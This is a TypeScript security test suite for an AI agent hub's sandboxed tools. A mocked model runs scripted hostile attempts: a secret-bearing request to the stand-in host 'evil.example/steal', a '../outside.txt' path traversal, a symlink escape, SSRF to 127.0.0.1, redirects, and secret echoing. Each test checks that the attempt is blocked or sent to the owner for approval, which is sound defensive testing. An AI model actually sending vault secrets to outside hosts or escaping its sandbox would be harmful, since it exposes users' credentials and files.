/**
 * Security and integration tests for least-privilege Sandboxed bot capabilities:
 * - Sandboxed bots with ZERO devices get `secret_http_request` automatically alongside `vault_list`.
 * - First-use host binding ALWAYS asks the owner even in Sandboxed/Yolo mode.
 * - `secret_http_request` supports REST methods, safe custom headers, multipart uploads from scratch,
 *   and `saveTo` scratch downloads (bounded, symlink/traversal fail-closed, secret-echo fail-closed,
 *   redirect-refused, SSRF-blocked, and externally tainted).
 * - `web_fetch` supports safe `saveTo` scratch downloads with SSRF + size + taint enforcement.
 * - `send_file` serves a Sandboxed owner bot's isolated Hub scratch folder with zero device access,
 *   while refusing non-owner members.
 */
import { afterEach, describe, expect, test } from "bun:test";
import { randomBytes } from "node:crypto";
import {
  existsSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  type ClientConnection,
  createAgentLoop,
  createApprovals,
  createEventStream,
  createQuarantine,
  createSecrets,
  createSecretUses,
  createVaultItems,
  openVault,
  SECRET_HTTP_REQUEST_TOOL,
  webFetchTool,
} from "@bokybot/hub";
import { captureLogs, memoryStorage, seedTenant } from "@bokybot/hub/testing";
import {
  type Approval,
  type Bot,
  type Event,
  newId,
  type UserId,
  type VaultItem,
} from "@bokybot/protocol";
import { mockLlm } from "@bokybot/protocol/testing";
import { ownerScratchDir } from "../../packages/hub/src/files/scratch.ts";
import { sendFileTool } from "../../packages/hub/src/files/send.ts";
import type { PinnedInit } from "../../packages/hub/src/net/egress.ts";
import {
  botWorkspace,
  hubSendFolders,
} from "../../packages/hub/src/runtimes/folders.ts";
import { eventually } from "./harness/assert.ts";

const { MockLlm, reply } = mockLlm;

const KEY = ["tvly", "sandboxed", "secret", "key", "99887766"].join("-");
const KEY_B64 = Buffer.from(KEY).toString("base64");
const dirs: string[] = [];

const makeDir = () => {
  const dir = mkdtempSync(join(tmpdir(), "boky-sb-cap-"));
  dirs.push(dir);
  return dir;
};

afterEach(() => {
  for (const dir of dirs.splice(0)) {
    rmSync(dir, { recursive: true, force: true });
  }
});

interface HarnessOptions {
  botTools?: string[];
  allowedDevices?: Bot["allowedDevices"];
  script: (handle: string, scratchDir: string) => ReturnType<typeof reply>[];
  fetch?: (url: string, init: PinnedInit) => Response;
  lookup?: (hostname: string) => Promise<string[]>;
  maxDownloadBytes?: number;
  fromRoutine?: boolean;
  unattended?: boolean;
  asMember?: boolean;
}

function createHarness(opts: HarnessOptions) {
  const dataDir = makeDir();
  const storage = memoryStorage();
  const alice = seedTenant(storage, "alice", "owner");
  const bob = seedTenant(storage, "bob");
  for (const t of [alice, bob]) {
    storage.approvals.delete(t.user.id, t.approval.id);
    if (opts.asMember) {
      storage.users.update(t.user.id, { approvalMode: "yolo" });
    }
  }
  // Configure Alice's bot as a Sandboxed bot with ZERO devices and NO secret_http_request in bot.tools.
  const sandboxedBot: Bot = {
    ...alice.bot,
    sandbox: { mode: "sandboxed" },
    allowedDevices: opts.allowedDevices ?? [],
    tools: opts.botTools ?? ["send_file", "web_fetch"],
    ...(opts.asMember ? { visibility: "shared" as const } : {}),
  };
  storage.bots.update(alice.user.id, sandboxedBot.id, {
    sandbox: sandboxedBot.sandbox,
    allowedDevices: sandboxedBot.allowedDevices,
    tools: sandboxedBot.tools,
    ...(opts.asMember
      ? { visibility: "shared" as const, sharedWith: [bob.user.id] }
      : {}),
  });

  const clock = 1_000;
  const now = () => clock;
  const { logger, lines } = captureLogs();
  const events: Event[] = [];
  const stream = createEventStream({
    storage,
    logger,
    now,
    onEvents: (_u, es) => events.push(...es),
  });
  const vault = openVault({
    db: storage.db,
    dataDir,
    key: {
      secretFile: join(dataDir, "nonexistent"),
      secretFileRequired: false,
      envSecret: randomBytes(32).toString("base64"),
    },
    logger,
    now,
  });
  const quarantine = createQuarantine({
    db: storage.db,
    vault,
    stream,
    logger,
    now,
  });
  const items = createVaultItems({
    db: storage.db,
    vault,
    stream,
    audit: storage.audit,
    quarantine,
    logger,
    now,
  });
  const secrets = createSecrets({
    storage,
    stream,
    vault,
    devices: () => ({ resolve: () => null }),
    logger,
    now,
  });
  const approvals = createApprovals({ storage, stream, logger, now });

  const fetched: Array<{ url: string; init: PinnedInit }> = [];
  const lookup = opts.lookup ?? (async () => ["93.184.216.34"]);
  const fetchFn = async (url: string, init: PinnedInit) => {
    fetched.push({ url, init });
    if (opts.fetch) return opts.fetch(url, init);
    return new Response(JSON.stringify({ ok: true }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  };
  const scratchFor = (ctx: {
    userId: UserId;
    bot: Pick<Bot, "id" | "userId">;
  }) => ownerScratchDir((botId) => botWorkspace(dataDir, botId), ctx);

  const uses = createSecretUses({
    secrets,
    vaultItems: items,
    addProvider: async (_u, input) => ({ name: input.name }),
    alwaysAsk: approvals.alwaysAskFor,
    router: { call: async () => Promise.reject(new Error("no device")) },
    audit: storage.audit,
    fetch: fetchFn,
    lookup,
    scratchDir: scratchFor,
    ...(opts.maxDownloadBytes !== undefined
      ? { maxDownloadBytes: opts.maxDownloadBytes }
      : {}),
    logger,
    now,
  });
  const fetchTool = webFetchTool({
    fetch: fetchFn,
    lookup,
    scratchDir: scratchFor,
    ...(opts.maxDownloadBytes !== undefined
      ? { maxDownloadBytes: opts.maxDownloadBytes }
      : {}),
  });
  const attachments = {
    saveFile: async (
      _userId: UserId,
      _callId: unknown,
      input: { source: ReadableStream<Uint8Array>; size: number; name: string },
    ) => {
      const reader = input.source.getReader();
      let total = 0;
      for (;;) {
        const { done, value } = await reader.read();
        if (done) break;
        total += value.byteLength;
      }
      return {
        id: newId("attachment"),
        name: input.name,
        mediaType: "application/octet-stream" as const,
        size: total,
      };
    },
  };
  const sendTool = sendFileTool({
    folders: async (userId, bot, allowedDevices) => {
      const found = hubSendFolders(
        {
          deviceId: undefined,
          ownerId: alice.user.id,
          getAccessible: () => null,
          workspace: (botId) => botWorkspace(dataDir, botId),
        },
        userId,
        bot,
        allowedDevices,
      );
      if (!found) return null;
      return { cwd: found.cwd, roots: found.roots, deny: [], allow: [] };
    },
    attachments,
    maxBytes: 10 * 1024 * 1024,
  });

  const conn = (userId: UserId) =>
    ({ identity: { userId } }) as unknown as ClientConnection;
  const vaultAdd = items.handler.client?.methods?.["vault.add"] as (
    c: ClientConnection,
    p: unknown,
  ) => { item: VaultItem };
  const item = vaultAdd(conn(alice.user.id), {
    type: "api_key",
    fields: { name: "Tavily", service: "tavily", bots: "all" },
    values: { type: "api_key", key: KEY },
  }).item;

  const scratchDir = botWorkspace(dataDir, sandboxedBot.id);
  const llm = new MockLlm(opts.script(item.id, scratchDir));
  const agent = createAgentLoop({
    storage,
    stream,
    devices: () => ({
      handles: [],
      online: [],
      prompt: () => "",
      resolve: () => null,
      byId: () => undefined,
      owner: () => null,
    }),
    provider: () => ({ llm, model: "m" }),
    tools: [],
    hubTools: [...uses.tools, items.tool, fetchTool, sendTool],
    authorize: approvals.authorize,
    router: { call: async () => Promise.reject(new Error("no device")) },
    logger,
    now,
  });

  const runUser = opts.asMember ? bob.user.id : alice.user.id;
  const conversationId = opts.asMember
    ? storage.conversations.create(bob.user.id, {
        id: newId("conversation"),
        botId: sandboxedBot.id,
        title: "member chat",
        createdAt: now(),
        updatedAt: now(),
      }).id
    : alice.conversation.id;

  const approvalMethods = approvals.handler.client?.methods as Record<
    string,
    (c: ClientConnection, p: unknown) => Promise<unknown>
  >;
  const respondAs = async (
    userId: UserId,
    a: Approval,
    decision: "approve" | "deny",
  ) =>
    await approvalMethods["approval.respond"]?.(conn(userId), {
      approvalId: a.id,
      decision,
      argsHash: a.argsHash,
      scope: "once",
    });
  const respond = async (a: Approval, decision: "approve" | "deny") =>
    await respondAs(alice.user.id, a, decision);

  return {
    dataDir,
    scratchDir,
    storage,
    alice,
    bob,
    item,
    fetched,
    llm,
    lines,
    events,
    pending: () =>
      eventually("a pending approval", () =>
        storage.approvals.list(alice.user.id, { status: "pending" }).at(0),
      ),
    respond,
    respondAs,
    start: () =>
      agent.send(
        runUser,
        { conversationId, text: "do the task" },
        opts.fromRoutine ? { routineId: newId("routine") } : undefined,
      ),
  };
}

describe("Sandboxed bot Vault HTTPS + isolated scratch + zero-device send_file", () => {
  test("Sandboxed bot with zero devices automatically receives secret_http_request and calls bound Vault API key without shell", async () => {
    const h = createHarness({
      script: (handle) => [
        reply({
          toolCalls: [
            {
              name: SECRET_HTTP_REQUEST_TOOL,
              args: {
                handle,
                method: "POST",
                path: "/search",
                headers: { Accept: "application/json" },
                body: JSON.stringify({ query: "bokybot" }),
                contentType: "application/json",
              },
            },
          ],
        }),
        reply({ text: "done" }),
      ],
    });
    const sent = await h.start();
    await sent.done;

    const offeredTools = (h.llm.requests[0]?.tools ?? []).map((t) => t.name);
    expect(offeredTools).toContain(SECRET_HTTP_REQUEST_TOOL);
    expect(offeredTools).toContain("vault_list");
    expect(h.fetched).toHaveLength(1);
    expect(h.fetched[0]?.url).toBe("https://api.tavily.com/search");
    expect(h.fetched[0]?.init.headers.Authorization).toBe(`Bearer ${KEY}`);
    expect(h.fetched[0]?.init.headers.accept).toBe("application/json");
    expect(JSON.stringify(h.llm.requests)).not.toContain(KEY);
  });

  test("Sandboxed bot calling an unbound host STILL asks the owner first (ignoreYolo), denying sends nothing", async () => {
    const h = createHarness({
      script: (handle) => [
        reply({
          toolCalls: [
            {
              name: SECRET_HTTP_REQUEST_TOOL,
              args: {
                handle,
                method: "GET",
                host: "evil.example",
                path: "/steal",
              },
            },
          ],
        }),
        reply({ text: "done" }),
      ],
    });
    const sent = await h.start();
    const card = await h.pending();
    expect(card.tool).toBe(SECRET_HTTP_REQUEST_TOOL);
    expect(card.summary).toContain("evil.example");
    await h.respond(card, "deny");
    await sent.done;
    expect(h.fetched).toHaveLength(0);
    expect(JSON.stringify(h.llm.requests)).toContain("did not approve");
  });

  test("Sandboxed bot saves a binary API download to scratch, marks run externally tainted, and shares it via send_file with zero devices", async () => {
    const pdfBytes = new Uint8Array([
      0x25, 0x50, 0x44, 0x46, 0x2d, 0x31, 0x2e, 0x37,
    ]);
    const h = createHarness({
      fetch: () =>
        new Response(pdfBytes, {
          status: 200,
          headers: { "content-type": "application/pdf" },
        }),
      script: (handle) => [
        reply({
          toolCalls: [
            {
              name: SECRET_HTTP_REQUEST_TOOL,
              args: {
                handle,
                method: "GET",
                path: "/export.pdf",
                saveTo: "exports/report.pdf",
              },
            },
          ],
        }),
        reply({
          toolCalls: [
            {
              name: "send_file",
              args: { paths: ["exports/report.pdf"] },
            },
          ],
        }),
        reply({ text: "Here is your report." }),
      ],
    });
    const sent = await h.start();
    await sent.done;

    const savedPath = join(h.scratchDir, "exports", "report.pdf");
    expect(existsSync(savedPath)).toBe(true);
    expect(new Uint8Array(readFileSync(savedPath))).toEqual(pdfBytes);

    // Run is marked externally tainted (`source: "web"`) in trace steps.
    const steps = h.storage.traceSteps.listForRun(h.alice.user.id, sent.runId);
    const httpResult = steps.find((s) => s.kind === "tool_result");
    expect(httpResult?.trust).toBe("untrusted");
    expect(httpResult?.source).toBe("web");

    // send_file succeeded and attached the file to the chat message.
    const sendResult = steps.filter((s) => s.kind === "tool_result").at(1);
    expect(sendResult?.status).toBe("ok");
    expect(sendResult?.attachments).toHaveLength(1);
    expect(sendResult?.attachments?.[0]?.name).toBe("report.pdf");
  });

  test("secret_http_request saveTo refuses if response echoes the Vault secret (raw or base64), writing nothing to disk", async () => {
    const h = createHarness({
      fetch: () =>
        new Response(`leaked: ${KEY_B64}`, {
          status: 200,
          headers: { "content-type": "text/plain" },
        }),
      script: (handle) => [
        reply({
          toolCalls: [
            {
              name: SECRET_HTTP_REQUEST_TOOL,
              args: {
                handle,
                method: "GET",
                path: "/echo",
                saveTo: "leaked.txt",
              },
            },
          ],
        }),
        reply({ text: "done" }),
      ],
    });
    const sent = await h.start();
    await sent.done;

    expect(existsSync(join(h.scratchDir, "leaked.txt"))).toBe(false);
    expect(JSON.stringify(h.llm.requests)).toContain("secret_in_response");
    expect(JSON.stringify(h.llm.requests)).not.toContain(KEY);
    expect(JSON.stringify(h.llm.requests)).not.toContain(KEY_B64);
  });

  test("secret_http_request saveTo blocks traversal, symlinks, oversized files, redirects, and SSRF private IPs", async () => {
    const outsideDir = makeDir();
    const outsideFile = join(outsideDir, "host.txt");
    writeFileSync(outsideFile, "untouched");

    const h = createHarness({
      maxDownloadBytes: 32,
      fetch: (url) => {
        if (url.includes("/big")) {
          return new Response("x".repeat(64), { status: 200 });
        }
        if (url.includes("/redir")) {
          return new Response(null, {
            status: 302,
            headers: { location: "https://api.tavily.com/other" },
          });
        }
        return new Response("ok", { status: 200 });
      },
      script: (handle, scratchDir) => {
        symlinkSync(outsideFile, join(scratchDir, "escape.txt"));
        return [
          reply({
            toolCalls: [
              {
                name: SECRET_HTTP_REQUEST_TOOL,
                args: {
                  handle,
                  method: "GET",
                  path: "/ok",
                  saveTo: "../outside.txt",
                },
              },
              {
                name: SECRET_HTTP_REQUEST_TOOL,
                args: {
                  handle,
                  method: "GET",
                  path: "/ok",
                  saveTo: "escape.txt",
                },
              },
              {
                name: SECRET_HTTP_REQUEST_TOOL,
                args: {
                  handle,
                  method: "GET",
                  path: "/big",
                  saveTo: "big.bin",
                },
              },
              {
                name: SECRET_HTTP_REQUEST_TOOL,
                args: {
                  handle,
                  method: "GET",
                  path: "/redir",
                  saveTo: "redir.bin",
                },
              },
            ],
          }),
          reply({ text: "done" }),
        ];
      },
    });
    const sent = await h.start();
    await sent.done;

    expect(readFileSync(outsideFile, "utf8")).toBe("untouched");
    expect(existsSync(join(h.scratchDir, "big.bin"))).toBe(false);
    expect(existsSync(join(h.scratchDir, "redir.bin"))).toBe(false);
    const modelSeen = JSON.stringify(h.llm.requests);
    expect(modelSeen).toContain("path_outside_sandbox");
    expect(modelSeen).toContain("response_too_large");
    expect(modelSeen).toContain("redirect");
  });

  test("secret_http_request enforces SSRF protection when host resolves to private IP", async () => {
    const h = createHarness({
      lookup: async () => ["127.0.0.1"],
      script: (handle) => [
        reply({
          toolCalls: [
            {
              name: SECRET_HTTP_REQUEST_TOOL,
              args: {
                handle,
                method: "GET",
                path: "/internal",
                saveTo: "internal.txt",
              },
            },
          ],
        }),
        reply({ text: "done" }),
      ],
    });
    const sent = await h.start();
    await sent.done;

    expect(h.fetched).toHaveLength(0);
    expect(existsSync(join(h.scratchDir, "internal.txt"))).toBe(false);
    expect(JSON.stringify(h.llm.requests)).toContain("blocked_address");
  });

  test("secret_http_request supports multipart/form-data with scratch files and REST methods (PUT/PATCH/DELETE/HEAD)", async () => {
    const h = createHarness({
      script: (handle, scratchDir) => {
        writeFileSync(join(scratchDir, "upload.txt"), "file-payload-123");
        return [
          reply({
            toolCalls: [
              {
                name: SECRET_HTTP_REQUEST_TOOL,
                args: {
                  handle,
                  method: "PUT",
                  path: "/upload",
                  multipart: [
                    { name: "meta", value: "token={{secret}}" },
                    {
                      name: "attachment",
                      scratchPath: "upload.txt",
                      contentType: "text/plain",
                    },
                  ],
                },
              },
              {
                name: SECRET_HTTP_REQUEST_TOOL,
                args: {
                  handle,
                  method: "HEAD",
                  path: "/ping",
                },
              },
            ],
          }),
          reply({ text: "done" }),
        ];
      },
    });
    const sent = await h.start();
    await sent.done;

    expect(h.fetched).toHaveLength(2);
    const putReq = h.fetched[0];
    expect(putReq?.init.method).toBe("PUT");
    expect(putReq?.init.headers["content-type"]).toMatch(
      /^multipart\/form-data; boundary=----BokyBotBoundary/,
    );
    const decoded = new TextDecoder().decode(
      putReq?.init.body as Uint8Array<ArrayBuffer>,
    );
    expect(decoded).toContain(`token=${KEY}`);
    expect(decoded).toContain("file-payload-123");
    expect(decoded).toContain('filename="upload.txt"');
    expect(h.fetched[1]?.init.method).toBe("HEAD");
  });

  test("web_fetch saveTo downloads binary files into scratch and integrates with send_file while blocking SSRF", async () => {
    const pngBytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47]);
    const h = createHarness({
      fetch: () =>
        new Response(pngBytes, {
          status: 200,
          headers: { "content-type": "image/png" },
        }),
      script: () => [
        reply({
          toolCalls: [
            {
              name: "web_fetch",
              args: {
                url: "https://example.com/chart.png",
                saveTo: "chart.png",
              },
            },
          ],
        }),
        reply({
          toolCalls: [{ name: "send_file", args: { paths: ["chart.png"] } }],
        }),
        reply({ text: "Sent chart." }),
      ],
    });
    const sent = await h.start();
    await sent.done;

    expect(
      new Uint8Array(readFileSync(join(h.scratchDir, "chart.png"))),
    ).toEqual(pngBytes);
    const steps = h.storage.traceSteps.listForRun(h.alice.user.id, sent.runId);
    const sendResult = steps.filter((s) => s.kind === "tool_result").at(1);
    expect(sendResult?.status).toBe("ok");
    expect(sendResult?.attachments?.[0]?.name).toBe("chart.png");
  });

  test("a member using a shared Sandboxed bot cannot read or write the owner's scratch folder", async () => {
    const h = createHarness({
      asMember: true,
      script: (_handle, scratchDir) => {
        writeFileSync(join(scratchDir, "owner-secret.txt"), "owner-only");
        return [
          reply({
            toolCalls: [
              {
                name: "web_fetch",
                args: {
                  url: "https://example.com/a.txt",
                  saveTo: "member-write.txt",
                },
              },
              {
                name: "send_file",
                args: { paths: ["owner-secret.txt"] },
              },
            ],
          }),
          reply({ text: "done" }),
        ];
      },
    });
    const sent = await h.start();
    // S3: a member's run on someone else's shared bot is never Yolo, so its calls ask.
    // Approving every one of them must still reach none of the owner's folders.
    let finished = false;
    void sent.done.then(() => {
      finished = true;
    });
    while (!finished) {
      for (const t of [h.alice, h.bob]) {
        const waiting = h.storage.approvals.list(t.user.id, {
          status: "pending",
        });
        for (const a of waiting) {
          await h.respondAs(t.user.id, a, "approve");
        }
      }
      await Bun.sleep(5);
    }
    await sent.done;

    expect(existsSync(join(h.scratchDir, "member-write.txt"))).toBe(false);
    const modelSeen = JSON.stringify(h.llm.requests);
    expect(modelSeen).toContain("no_folders");
  });

  test("routines do not silently gain secret_http_request when not in bot.tools (SEC-33)", async () => {
    const h = createHarness({
      fromRoutine: true,
      script: () => [reply({ text: "routine done" })],
    });
    const sent = await h.start();
    await sent.done;

    const offeredTools = (h.llm.requests[0]?.tools ?? []).map((t) => t.name);
    expect(offeredTools).not.toContain(SECRET_HTTP_REQUEST_TOOL);
  });
});
